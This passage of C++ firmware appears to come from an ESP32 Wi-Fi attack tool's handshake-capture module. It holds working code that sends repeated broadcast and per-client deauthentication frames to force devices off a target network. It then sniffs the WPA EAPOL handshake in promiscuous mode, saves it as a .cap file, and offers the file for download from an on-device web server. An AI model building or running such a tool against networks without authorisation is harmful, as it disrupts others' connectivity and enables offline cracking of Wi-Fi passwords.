    total_frames_captured = 0;
    auth_captured = false;
    assoc_captured = false;
    handshake_started = false;
    for (int i = 0; i < 4; i++) eapol_types[i] = 0;
    
    Serial.printf("\n🔴 Starting capture for %s...\n", target.ssid.c_str());
    Serial.printf("📡 Channel: %d\n", target.ch);
    Serial.printf("📱 Existing clients: %d\n", clientCount);
    Serial.println("📋 Using BROADCAST DEAUTH on AP and all clients");
    
    if (deauth) {
        if (!webServerActive) {
            WiFi.mode(WIFI_AP_STA);
            WiFi.softAP("ESP32-Capture", "12345678", target.ch);
            delay(100);
        } else {
            esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
        }
    } else {
        WiFi.mode(WIFI_STA);
        WiFi.disconnect();
        delay(100);
    }
    
    esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
    
    if (!promiscuous_enabled) {
        esp_wifi_set_promiscuous(false);
        delay(50);
        esp_wifi_set_promiscuous_rx_cb(handshakePromiscuousRxCallback);
        esp_wifi_set_promiscuous(true);
        promiscuous_enabled = true;
        Serial.println("✅ Promiscuous mode enabled");
    }
    
    handshakePcapInit();
    
    if (deauth) {
        Serial.println("🔊 Sending BROADCAST DEAUTH to AP and all clients...");
        
        for (int round = 0; round < 5; round++) {
            for (int i = 0; i < 10; i++) {
                handshakeSendBroadcastDeauth();
                delay(2);
            }
            Serial.printf("  Round %d: %d deauth packets sent\n", round + 1, deauth_count);
            delay(50);
        }
        
        deauth_active = true;
        last_deauth_time = millis();
    }
    
    delay(500);
    showHandshakeMonitor(deauth);
}

void handshakeStartCaptureWithClient(bool deauth) {
    if (target.ssid == "") {
        Serial.println("No target selected.");
        return;
    }
    if (is_capturing) return;
    
    eapol_count = 0;
    with_deauth = deauth;
    is_capturing = true;
    deauth_active = deauth;
    deauth_count = 0;
    deauth_seq = 0;
    last_deauth_time = 0;
    beacon_captured = false;
    capture_completed = false;
    capture_start_time = millis();
    last_eapol_time = 0;
    total_frames_captured = 0;
    auth_captured = false;
    assoc_captured = false;
    handshake_started = false;
    for (int i = 0; i < 4; i++) eapol_types[i] = 0;
    
    Serial.printf("\n🔴 Starting capture for %s...\n", target.ssid.c_str());
    Serial.printf("📡 Channel: %d\n", target.ch);
    Serial.println("📋 Using BROADCAST DEAUTH on AP and all clients");
    
    if (deauth) {
        if (!webServerActive) {
            WiFi.mode(WIFI_AP_STA);
            WiFi.softAP("ESP32-Capture", "12345678", target.ch);
            delay(100);
        } else {
            esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
        }
    } else {
        WiFi.mode(WIFI_STA);
        WiFi.disconnect();
        delay(100);
    }
    
    esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
    
    if (!promiscuous_enabled) {
        esp_wifi_set_promiscuous(false);
        delay(50);
        esp_wifi_set_promiscuous_rx_cb(handshakePromiscuousRxCallback);
        esp_wifi_set_promiscuous(true);
        promiscuous_enabled = true;
        Serial.println("✅ Promiscuous mode enabled");
    }
    
    handshakePcapInit();
    
    if (deauth) {
        Serial.println("🔊 Sending BROADCAST DEAUTH to AP and all clients...");
        
        for (int round = 0; round < 5; round++) {
            for (int i = 0; i < 10; i++) {
                handshakeSendBroadcastDeauth();
                delay(2);
            }
            Serial.printf("  Round %d: %d deauth packets sent\n", round + 1, deauth_count);
            delay(50);
        }
        
        // Also deauth specific clients if any
        int connectedCount = 0;
        for (int i = 0; i < clientCount; i++) {
            if (clients[i].is_connected) connectedCount++;
        }
        
        if (connectedCount > 0) {
            Serial.printf("🎯 Also deauthing %d connected clients...\n", connectedCount);
            for (int round = 0; round < 3; round++) {
                for (int i = 0; i < clientCount; i++) {
                    if (clients[i].is_connected) {
                        handshakeDeauthClient(clients[i].mac);
                        delay(2);
                    }
                }
                delay(50);
            }
        }
        
        deauth_active = true;
        last_deauth_time = millis();
    }
    
    delay(500);
    showHandshakeMonitor(deauth);
}

void handshakeStopCapture() {
    if (!is_capturing) return;
    
    if (promiscuous_enabled) {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        promiscuous_enabled = false;
    }
    
    if (pcap_buffer && pcap_size > 0 && !capture_completed) {
        if (eapol_count >= 4) {
            handshakeSaveHandshake();
        } else if (eapol_count >= 2) {
            Serial.printf("⚠️ Partial handshake (%d EAPOL frames). Saving anyway...\n", eapol_count);
            handshakeSaveHandshake();
        } else {
            Serial.printf("❌ Not enough EAPOL frames (%d). Discarding capture.\n", eapol_count);
            if (pcap_buffer) {
                free(pcap_buffer);
                pcap_buffer = nullptr;
                pcap_size = 0;
            }
        }
    } else {
        if (pcap_buffer) {
            free(pcap_buffer);
            pcap_buffer = nullptr;
            pcap_size = 0;
        }
    }
    
    is_capturing = false;
    deauth_active = false;
    eapol_count = 0;
    beacon_captured = false;
    capture_completed = false;
    
    if (with_deauth && !webServerActive) {
        WiFi.softAPdisconnect(true);
        WiFi.mode(WIFI_STA);
        delay(100);
    }
    
    showHandshakeMainMenu();
}

String handshakeSanitizeFilename(String input) {
    String result = input;
    result.replace(" ", "_");
    result.replace("-", "_");
    result.replace(".", "_");
    result.replace("(", "");
    result.replace(")", "");
    result.replace("[", "");
    result.replace("]", "");
    result.replace("{", "");
    result.replace("}", "");
    result.replace("<", "");
    result.replace(">", "");
    result.replace(":", "");
    result.replace(";", "");
    result.replace("'", "");
    result.replace("\"", "");
    result.replace("?", "");
    result.replace("!", "");
    result.replace("@", "");
    result.replace("#", "");
    result.replace("$", "");
    result.replace("%", "");
    result.replace("^", "");
    result.replace("&", "");
    result.replace("*", "");
    result.replace("+", "");
    result.replace("=", "");
    result.replace("/", "");
    result.replace("\\", "");
    result.replace("|", "");
    result.replace("~", "");
    result.replace("`", "");
    result.replace(",", "_");
    while (result.indexOf("__") != -1) result.replace("__", "_");
    if (result.length() > 30) result = result.substring(0, 30);
    if (result.length() == 0) result = "network";
    return result;
}

// =================================================
// BUTTON HANDLING
// =================================================
bool lastButtonState[4] = {HIGH, HIGH, HIGH, HIGH};
bool buttonState[4] = {HIGH, HIGH, HIGH, HIGH};
unsigned long lastDebounceTime[4] = {0, 0, 0, 0};
const unsigned long debounceDelay = 50;

void handleHandshakeButtons() {
    static unsigned long lastButtonTime = 0;
    unsigned long now = millis();
    if (now - lastButtonTime < 200) return;
    
    if (isButtonPressed(BTN_BACK)) {
        lastButtonTime = now;
        if (inSubMenu) {
            if (subMenuType == 2) {
                stopWebServer();
            }
            if (subMenuType == 4) {
                inSubMenu = false;
                subMenuType = 0;
                handshakeMenuLevel = 0;
                handshakeMenuIndex = 0;
                clientListIndex = 0;
                clientEmptyIndex = 0;
                showHandshakeMainMenu();
                return;
            }
            inSubMenu = false;
            subMenuType = 0;
            handshakeMenuLevel = 0;
            handshakeMenuIndex = 0;
            clientListIndex = 0;
            clientEmptyIndex = 0;
            showHandshakeMainMenu();
        } else if (is_capturing) {
            handshakeStopCapture();
        } else {
            exitModule();
            return;
        }
        return;
    }
    
    if (isButtonPressed(BTN_UP)) {
        lastButtonTime = now;
        
        if (handshakeMenuLevel == 0) {
            handshakeMenuIndex = (handshakeMenuIndex - 1 + handshakeMainCount) % handshakeMainCount;
            drawScrollingMenu(handshakeMainItems, handshakeMainCount, handshakeMenuIndex, 4, "Handshake Capture", 18);
        } 
        else if (handshakeMenuLevel == 1) {
            int count = 0;
            for (int i = 0; i < 20; i++) {
                if (networks[i].ssid != "") count++;
            }
            if (count > 0) {
                int totalItems = count + 1;
                handshakeMenuIndex = (handshakeMenuIndex - 1 + totalItems) % totalItems;
                showHandshakeNetworkList();
            }
        } 
        else if (handshakeMenuLevel == 2) {
            int count = 0;
            File root = SPIFFS.open("/");
            if (root) {
                File file = root.openNextFile();
                while (file) {
                    String name = file.name();
                    if (name.endsWith(".cap")) count++;
                    file = root.openNextFile();
                }
                root.close();
            }
            int totalItems = count + 2;
            handshakeMenuIndex = (handshakeMenuIndex - 1 + totalItems) % totalItems;
            showHandshakeFileList();
        }
        else if (handshakeMenuLevel == 4) {
            if (clientCount > 0) {
                int totalItems = clientCount + 1;
                clientListIndex = (clientListIndex - 1 + totalItems) % totalItems;
                showClientList();
            } else {
                int totalItems = 3;
                clientEmptyIndex = (clientEmptyIndex - 1 + totalItems) % totalItems;
                showClientList();
            }
        }
        return;
    }
    
    if (isButtonPressed(BTN_DOWN)) {
        lastButtonTime = now;
        
        if (handshakeMenuLevel == 0) {
            handshakeMenuIndex = (handshakeMenuIndex + 1) % handshakeMainCount;
            drawScrollingMenu(handshakeMainItems, handshakeMainCount, handshakeMenuIndex, 4, "Handshake Capture", 18);
        } 
        else if (handshakeMenuLevel == 1) {
            int count = 0;
            for (int i = 0; i < 20; i++) {
                if (networks[i].ssid != "") count++;
            }
            if (count > 0) {
                int totalItems = count + 1;
                handshakeMenuIndex = (handshakeMenuIndex + 1) % totalItems;
                showHandshakeNetworkList();
            }
        } 
        else if (handshakeMenuLevel == 2) {
            int count = 0;
            File root = SPIFFS.open("/");
            if (root) {
                File file = root.openNextFile();
                while (file) {
                    String name = file.name();
                    if (name.endsWith(".cap")) count++;
                    file = root.openNextFile();
                }
                root.close();
            }
            int totalItems = count + 2;
            handshakeMenuIndex = (handshakeMenuIndex + 1) % totalItems;
            showHandshakeFileList();
        }
        else if (handshakeMenuLevel == 4) {
            if (clientCount > 0) {
                int totalItems = clientCount + 1;
                clientListIndex = (clientListIndex + 1) % totalItems;
                showClientList();
            } else {
                int totalItems = 3;
                clientEmptyIndex = (clientEmptyIndex + 1) % totalItems;
                showClientList();
            }
        }
        return;
    }
    
    if (isButtonPressed(BTN_SELECT)) {
        lastButtonTime = now;
        
        if (handshakeMenuLevel == 0) {
            switch(handshakeMenuIndex) {
                case 0: handshakeScanNetworks(); break;
                case 1: 
                    handshakeMenuIndex = 0;
                    showHandshakeNetworkList(); 
                    break;
                case 2:
                    clientListIndex = 0;
                    clientEmptyIndex = 0;
                    showClientList();
                    break;
                case 3: 
                    if (clientCount > 0 && clientListIndex < clientCount) {
                        handshakeStartCaptureWithClient(true);
                    } else {
                        handshakeStartCapture(true);
                    }
                    break;
                case 4: handshakeStartCapture(false); break;
                case 5: handshakeStopCapture(); break;
                case 6: startWebServer(); showHandshakeFileList(); break;
                case 7: 
                    if (is_capturing) handshakeStopCapture();
                    exitModule();
                    return;
            }
            return;
        }
        
        if (handshakeMenuLevel == 1) {
            int count = 0;
            for (int i = 0; i < 20; i++) {
                if (networks[i].ssid != "") count++;
            }
            if (count > 0 && handshakeMenuIndex < count) {
                selectHandshakeNetwork();
            } else {
                inSubMenu = false;
                subMenuType = 0;
                handshakeMenuLevel = 0;
                handshakeMenuIndex = 0;
                clientListIndex = 0;
                clientEmptyIndex = 0;
                showHandshakeMainMenu();
            }
            return;
        }
        
        if (handshakeMenuLevel == 2) {
            int fileCount = 0;
            File root = SPIFFS.open("/");
            if (root) {
                File file = root.openNextFile();
                while (file) {
                    String name = file.name();
                    if (name.endsWith(".cap")) fileCount++;
                    file = root.openNextFile();
                }
                root.close();
            }
            
            if (handshakeMenuIndex > 0 && handshakeMenuIndex <= fileCount) {
                showHandshakeFileList();
            } else if (handshakeMenuIndex == fileCount + 1) {
                inSubMenu = false;
                subMenuType = 0;
                handshakeMenuLevel = 0;
                handshakeMenuIndex = 0;
                clientListIndex = 0;
                clientEmptyIndex = 0;
                if (webServerActive) stopWebServer();
                showHandshakeMainMenu();
            }
            return;
        }
        
        if (handshakeMenuLevel == 4) {
            if (clientCount > 0 && clientListIndex < clientCount) {
                handshakeStartCaptureWithClient(true);
            } else if (clientCount == 0) {
                if (clientEmptyIndex == 1) {
                    handshakeScanNetworks();
                } else if (clientEmptyIndex == 2) {
                    inSubMenu = false;
                    subMenuType = 0;
                    handshakeMenuLevel = 0;
                    handshakeMenuIndex = 0;
                    clientListIndex = 0;
                    clientEmptyIndex = 0;
                    showHandshakeMainMenu();
                }
            } else {
                inSubMenu = false;
                subMenuType = 0;
                handshakeMenuLevel = 0;
                handshakeMenuIndex = 0;
                clientListIndex = 0;
                clientEmptyIndex = 0;
                showHandshakeMainMenu();
            }
            return;
        }
    }
}

// =================================================
// SETUP
// =================================================
void handshakeCaptureSetup() {
    Serial.println("\nHandshake Capture Module");
    Serial.println("================================");
    
    if (!SPIFFS.begin(false)) {
        SPIFFS.format();
        SPIFFS.begin(false);
    }
    
    Serial.printf("SPIFFS Total: %d bytes\n", SPIFFS.totalBytes());
    
    memset(networks, 0, sizeof(networks));
    memset(clients, 0, sizeof(clients));
    target.ssid = "";
    pcap_buffer = nullptr;
    pcap_size = 0;
    is_capturing = false;
    capture_completed = false;
    eapol_count = 0;
    promiscuous_enabled = false;
    clientCount = 0;
    wifi_initialized = false;
    webServerActive = false;
    inSubMenu = false;
    subMenuType = 0;
    handshakeMenuIndex = 0;
    handshakeMenuLevel = 0;
    clientListIndex = 0;
    clientEmptyIndex = 0;
    total_frames_captured = 0;
    for (int i = 0; i < 4; i++) eapol_types[i] = 0;
    
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);
    wifi_initialized = true;
    
    showHandshakeMainMenu();
    
    Serial.println("✅ Handshake Capture Ready");
    Serial.println("📥 Download files via Web Server: http://192.168.4.1");
    Serial.println("📋 Using BROADCAST DEAUTH on AP and all clients");
}

// =================================================
// LOOP
// =================================================
void handshakeCaptureLoop() {
    if (is_capturing && with_deauth && !capture_completed && deauth_active) {
        unsigned long now = millis();
        
        if (now - last_deauth_time > DEAUTH_INTERVAL_MS) {
            handshakeSendBroadcastDeauth();
            last_deauth_time = now;
        }
        
        // Increase timeout to 120 seconds for slower handshakes
        if (now - capture_start_time > 120000 && eapol_count == 0) {
            Serial.println("⏰ Timeout: No EAPOL frames detected after 120 seconds");
            handshakeStopCapture();
        }
        // If handshake started but incomplete, wait longer
        else if (handshake_started && eapol_count < 4 && (now - last_eapol_time > 30000)) {
            Serial.println("⏰ No new EAPOL frames for 30 seconds. Stopping...");
            handshakeStopCapture();
        }
    }
    
    if (inSubMenu && subMenuType == 3) {
        updateHandshakeMonitor();
    }
    
    if (webServerActive) {
        handleWebServer();
    }
    
    handleHandshakeButtons();
    delay(10);
}

// =================================================
// CLEANUP
// =================================================
void handshakeCleanup() {
    Serial.println("🧹 Handshake capture cleanup...");
    unsigned long startTime = millis();
    
    if (is_capturing) {
        handshakeStopCapture();
        delay(100);
    }
    
    if (promiscuous_enabled) {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        promiscuous_enabled = false;
    }
    
    if (webServerActive) {
        stopWebServer();
    }
    
    if (pcap_buffer) {
        free(pcap_buffer);
        pcap_buffer = nullptr;
        pcap_size = 0;
    }
    
    WiFi.disconnect(true);
    WiFi.mode(WIFI_OFF);
    delay(100);
    
    is_capturing = false;
    capture_completed = false;
    eapol_count = 0;
    inSubMenu = false;
    subMenuType = 0;
    clientCount = 0;
    deauth_count = 0;
    deauth_seq = 0;
    handshakeMenuIndex = 0;
    handshakeMenuLevel = 0;
    clientListIndex = 0;
    clientEmptyIndex = 0;
    total_frames_captured = 0;
    for (int i = 0; i < 4; i++) eapol_types[i] = 0;
    
    Serial.printf("✅ Handshake capture cleanup complete (%lu ms)\n", millis() - startTime);
}